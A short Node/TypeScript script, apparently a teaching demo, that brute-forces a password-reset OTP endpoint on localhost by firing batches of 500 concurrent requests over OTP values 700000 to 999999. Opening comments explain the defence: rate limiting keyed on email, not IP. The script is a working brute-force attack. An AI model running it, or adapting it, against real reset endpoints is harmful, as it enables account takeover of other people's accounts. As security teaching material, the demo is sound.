//this is a simple brute force attack script that tries to reset the password of a user by sending multiple OTPs to the server. It uses axios to send HTTP requests to the server and checks if the response indicates a successful password reset. The script iterates through a range of OTP values, sending requests in batches of 500, and logs the results.
//to avoid this we use rate limiting we can use express-rate-limiting 
//many rate limit uses IP address to limit the no of request
// but we should use email for rate limiting as the attacker can change the IP address to bypass the limit.

const axios = require('axios');
``

async function sendRequest(otp:string){
   let data = JSON.stringify({
  "email": "ved@gmail.com",
  "resetpassword": "iamhacker",
  "otp": otp
});

let config = {
  method: 'post',
  maxBodyLength: Infinity,
  url: 'http://localhost:3000/verify-otp',
  headers: { 
    'Content-Type': 'application/json'
  },
  data : data
};

 

return axios.request(config);
}


async function main(){
    for(let i=700000;i<1000000;i+=500){
         let promises=[];
         console.log(`sending request ${i}`);

         for(let j=i;j<i+500;j++){
            promises.push(sendRequest(j.toString()).then(res=>{
                if(res.data.success){
                    console.log(`password reset correctly`);
                }
            }).catch(err=>{}));
         }
     await Promise.all(promises);
    }
}

main();